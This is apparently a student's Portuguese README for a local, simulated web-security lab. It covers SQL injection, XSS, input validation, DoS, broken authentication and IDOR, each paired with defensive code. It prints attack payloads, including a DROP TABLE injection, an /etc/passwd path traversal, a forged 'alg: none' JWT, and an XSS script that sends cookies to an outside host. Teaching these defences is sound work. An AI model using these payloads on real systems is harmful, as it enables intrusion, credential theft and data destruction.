# SegLab — Atividade Segurança de Dados

## Igor Trindade Tomaz, RA: 761551

> Ambiente 100% local, sem dados reais em risco.

---

## ⚠️ Aviso Educacional

Este laboratório foi criado exclusivamente para minha atividade de Segurança de Dados. Todas as vulnerabilidades são **simuladas** em JavaScript puro no navegador — nenhum servidor real é atacado

---

## 🧭 Estrutura do Projeto

```
seg-lab/
├── index.html              # Página principal (menu dos módulos)
├── css/
│   └── shared.css          # Estilos compartilhados
└── pages/
    ├── sql-injection.html  # 01 — SQL Injection
    ├── xss.html            # 02 — Cross-Site Scripting
    ├── invalid-input.html  # 03 — Input Inválido
    ├── dos.html            # 04 — Denial of Service
    ├── broken-auth.html    # 05 — Broken Authentication
    └── idor.html           # 06 — IDOR
```

## 🚀 Como Executar

Basta clonar o projeto e abrir o arquivo `index.html`.  
Não precisa de servidor, Python, Node ou qualquer dependência.

```bash
# Opção 1: abrir direto
open index.html          # macOS
start index.html         # Windows
xdg-open index.html      # Linux

# Opção 2: servidor local simples (opcional)
python -m http.server 8080
# Acesse: http://localhost:8080
```

---

## 📋 Vulnerabilidades

### 01 — SQL Injection

Ocorre quando input do usuário é concatenado diretamente em queries SQL sem parametrização. O atacante pode manipular a lógica da consulta.

**Payloads demonstrados:**
```
# Bypass de autenticação
admin' --

# UNION para exfiltração de dados
' UNION SELECT username,password FROM users --

# Destruição de dados
'; DROP TABLE users; --
```

**Defesa — Prepared Statements:**
```python
# ❌ VULNERÁVEL
query = f"SELECT * FROM users WHERE username = '{user}'"

# ✅ SEGURO
query = "SELECT * FROM users WHERE username = ?"
db.execute(query, (user,))

# ✅ ORM (SQLAlchemy) — parametriza automaticamente
User.query.filter_by(username=user).first()
```

---

### 02 — Cross-Site Scripting (XSS)

Injeção de código JavaScript que executa no navegador de outros usuários. Permite roubo de cookies, tokens de sessão e credenciais.

**Tipos:**
| Tipo | Descrição | Persistência |
|------|-----------|--------------|
| Reflected | Payload na URL | Não persiste |
| Stored | Payload salvo no banco | Persiste para todos |
| DOM-based | Manipulação via JS do front | Não chega ao servidor |

**Payloads demonstrados:**
```html
<!-- Roubo de cookie -->
<script>fetch('https://segdados.com?c='+document.cookie)</script>

<!-- Via atributo de evento -->
<img src=x onerror="stealCookies()">

<!-- Script direto -->
<script>alert('XSS')</script>
```

**Defesa:**
```javascript
// ❌ VULNERÁVEL
div.innerHTML = userInput;

// ✅ SEGURO
div.textContent = userInput;        // nunca interpreta HTML

// ✅ Com biblioteca (permite HTML seguro)
div.innerHTML = DOMPurify.sanitize(userInput);
```

```python
# Flask/Jinja2 — auto-escape habilitado por padrão
{{ user_comment }}        # ✅ seguro — escapa automaticamente
{{ user_comment | safe }} # ❌ PERIGOSO — não escapar
```

**Headers de proteção:**
```
Content-Security-Policy: default-src 'self'; script-src 'self'
Set-Cookie: session=abc; HttpOnly; Secure; SameSite=Strict
```

---

### 03 — Input Inválido

Endpoints que não validam tipo, tamanho, formato ou range do input ficam expostos a comportamentos inesperados, crashes e exploits lógicos.

**Cenários demonstrados:**

| Tipo | Exemplo | Impacto |
|------|---------|---------|
| Type Confusion | Enviar `"cem"` onde espera `float` | Crash / 500 |
| Boundary Violation | Desconto de `-50%` ou `999%` | Fraude |
| Path Traversal | `filename = "../../../etc/passwd"` | Leitura de arquivos do sistema |
| Buffer/Size | Payload de 50MB no campo nome | DoS por memória |

**Defesa com Pydantic (FastAPI):**
```python
from pydantic import BaseModel, Field, validator

class DiscountRequest(BaseModel):
    price: float = Field(gt=0, le=1_000_000)      # positivo, máx 1M
    discount: float = Field(ge=0, le=100)          # 0% a 100%
    filename: str = Field(max_length=255)

    @validator('filename')
    def no_traversal(cls, v):
        if '..' in v or v.startswith('/'):
            raise ValueError('Nome de arquivo inválido')
        return v
```

**Defesa contra Path Traversal:**
```python
import pathlib

BASE_DIR = pathlib.Path("/app/uploads")

def safe_download(filename: str):
    target = (BASE_DIR / filename).resolve()
    if not target.is_relative_to(BASE_DIR):
        raise PermissionError("Acesso negado")
    return target.read_bytes()
```

---

### 04 — DoS Simples (Denial of Service)

Um único atacante pode sobrecarregar um endpoint sem rate limiting, tornando o serviço indisponível para usuários legítimos.

**Vetores demonstrados:**
- **Request Flood:** centenas de requisições/segundo
- **Payload Bomb:** JSON/XML de vários MB por request
- **ReDoS:** input que causa backtracking catastrófico em regex
- **Slow Loris:** conexões lentas que esgotam o thread pool

**Defesa com Flask-Limiter:**
```python
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address

limiter = Limiter(app, key_func=get_remote_address)

@app.route('/api/search')
@limiter.limit("10 per second; 200 per minute")
def search():
    ...
```

**Defesa com FastAPI (slowapi):**
```python
from slowapi import Limiter, _rate_limit_exceeded_handler
from slowapi.util import get_remote_address
from slowapi.errors import RateLimitExceeded

limiter = Limiter(key_func=get_remote_address)
app.state.limiter = limiter
app.add_exception_handler(RateLimitExceeded, _rate_limit_exceeded_handler)

@app.get("/api/search")
@limiter.limit("10/second")
async def search(request: Request):
    ...
```

**Outras proteções:**
```python
# Flask — limite de tamanho do body
app.config['MAX_CONTENT_LENGTH'] = 1 * 1024 * 1024  # 1MB

# Timeout em operações de banco
db.execute(query, timeout=5)
```

---

### 05 — Broken Authentication

Abrange senhas sem limite de tentativas, JWTs mal configurados, tokens fracos e sessões sem expiração.

**Vulnerabilidades demonstradas:**

**1. Brute Force sem lockout:**
```python
# ❌ VULNERÁVEL — sem limite de tentativas
@app.route('/login', methods=['POST'])
def login():
    user = User.query.filter_by(
        username=request.json['username'],
        password=request.json['password']
    ).first()
    ...
```

**2. JWT com algoritmo "none":**
```python
# ❌ VULNERÁVEL — aceita qualquer algoritmo
payload = jwt.decode(token, SECRET, algorithms=None)

# Atacante forja token com alg: none:
# Header: {"alg":"none","typ":"JWT"}
# Payload: {"role":"admin"}
# Signature: (vazia)
```

**Defesa:**
```python
# Account lockout
import redis

def check_attempts(user):
    key = f"attempts:{user}"
    count = r.incr(key)
    if count == 1:
        r.expire(key, 900)  # 15 min
    if count > 5:
        raise TooManyAttempts()

# JWT seguro
payload = jwt.decode(
    token,
    SECRET_KEY,
    algorithms=["HS256"],                    # obrigatório!
    options={"require": ["exp", "sub"]}      # campos obrigatórios
)
```

---

### 06 — IDOR (Insecure Direct Object Reference)

Alterar um ID na requisição para acessar dados de outros usuários.

**Exemplo clássico:**
```
# Usuário logado acessa seu pedido
GET /api/orders/42  → 200 OK (legítimo)

# Altera o ID e acessa pedido de outro usuário
GET /api/orders/43  → 200 OK (VULNERÁVEL!)
GET /api/orders/1   → 200 OK — dados do admin!
```

**Defesa:**
```python
# ❌ VULNERÁVEL — sem checar ownership
@app.route('/api/orders/<int:order_id>')
@login_required
def get_order(order_id):
    return Order.query.get_or_404(order_id)

# ✅ SEGURO — filtra pelo usuário logado
@app.route('/api/orders/<int:order_id>')
@login_required
def get_order_safe(order_id):
    return Order.query.filter_by(
        id=order_id,
        user_id=current_user.id  # ← a chave!
    ).first_or_404()
```

**Alternativa — usar UUID:**
```python
import uuid

class Order(Base):
    # Sequencial: id=1, 2, 3... (previsível e enumerável)
    # UUID: "f47ac10b-58cc-4372-a567-0e02b2c3d479" (não enumerável)
    id = Column(String, default=lambda: str(uuid.uuid4()))
```

---

## 🛡️ Resumo das Defesas

| Vulnerabilidade | Defesa Principal | Biblioteca / Ferramenta |
|----------------|-----------------|------------------------|
| SQL Injection | Prepared Statements | SQLAlchemy, psycopg2 |
| XSS | `textContent` / DOMPurify / CSP | DOMPurify, Jinja2 auto-escape |
| Input Inválido | Validação de schema | Pydantic, Marshmallow |
| DoS | Rate limiting + tamanho máximo | flask-limiter, slowapi |
| Broken Auth | Lockout + JWT seguro | PyJWT, bcrypt |
| IDOR | Filtrar por user_id | ORM com ownership check |

---

## 📚 Referências

- [OWASP Top 10 2021](https://owasp.org/www-project-top-ten/)
- [OWASP API Security Top 10](https://owasp.org/www-project-api-security/)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [Documentação PyJWT](https://pyjwt.readthedocs.io/)
- [Documentação Pydantic](https://docs.pydantic.dev/)
- [Flask-Limiter](https://flask-limiter.readthedocs.io/)

---

*Desenvolvido para atividade acadêmica de Segurança de Dados — ambiente local, fins educacionais.*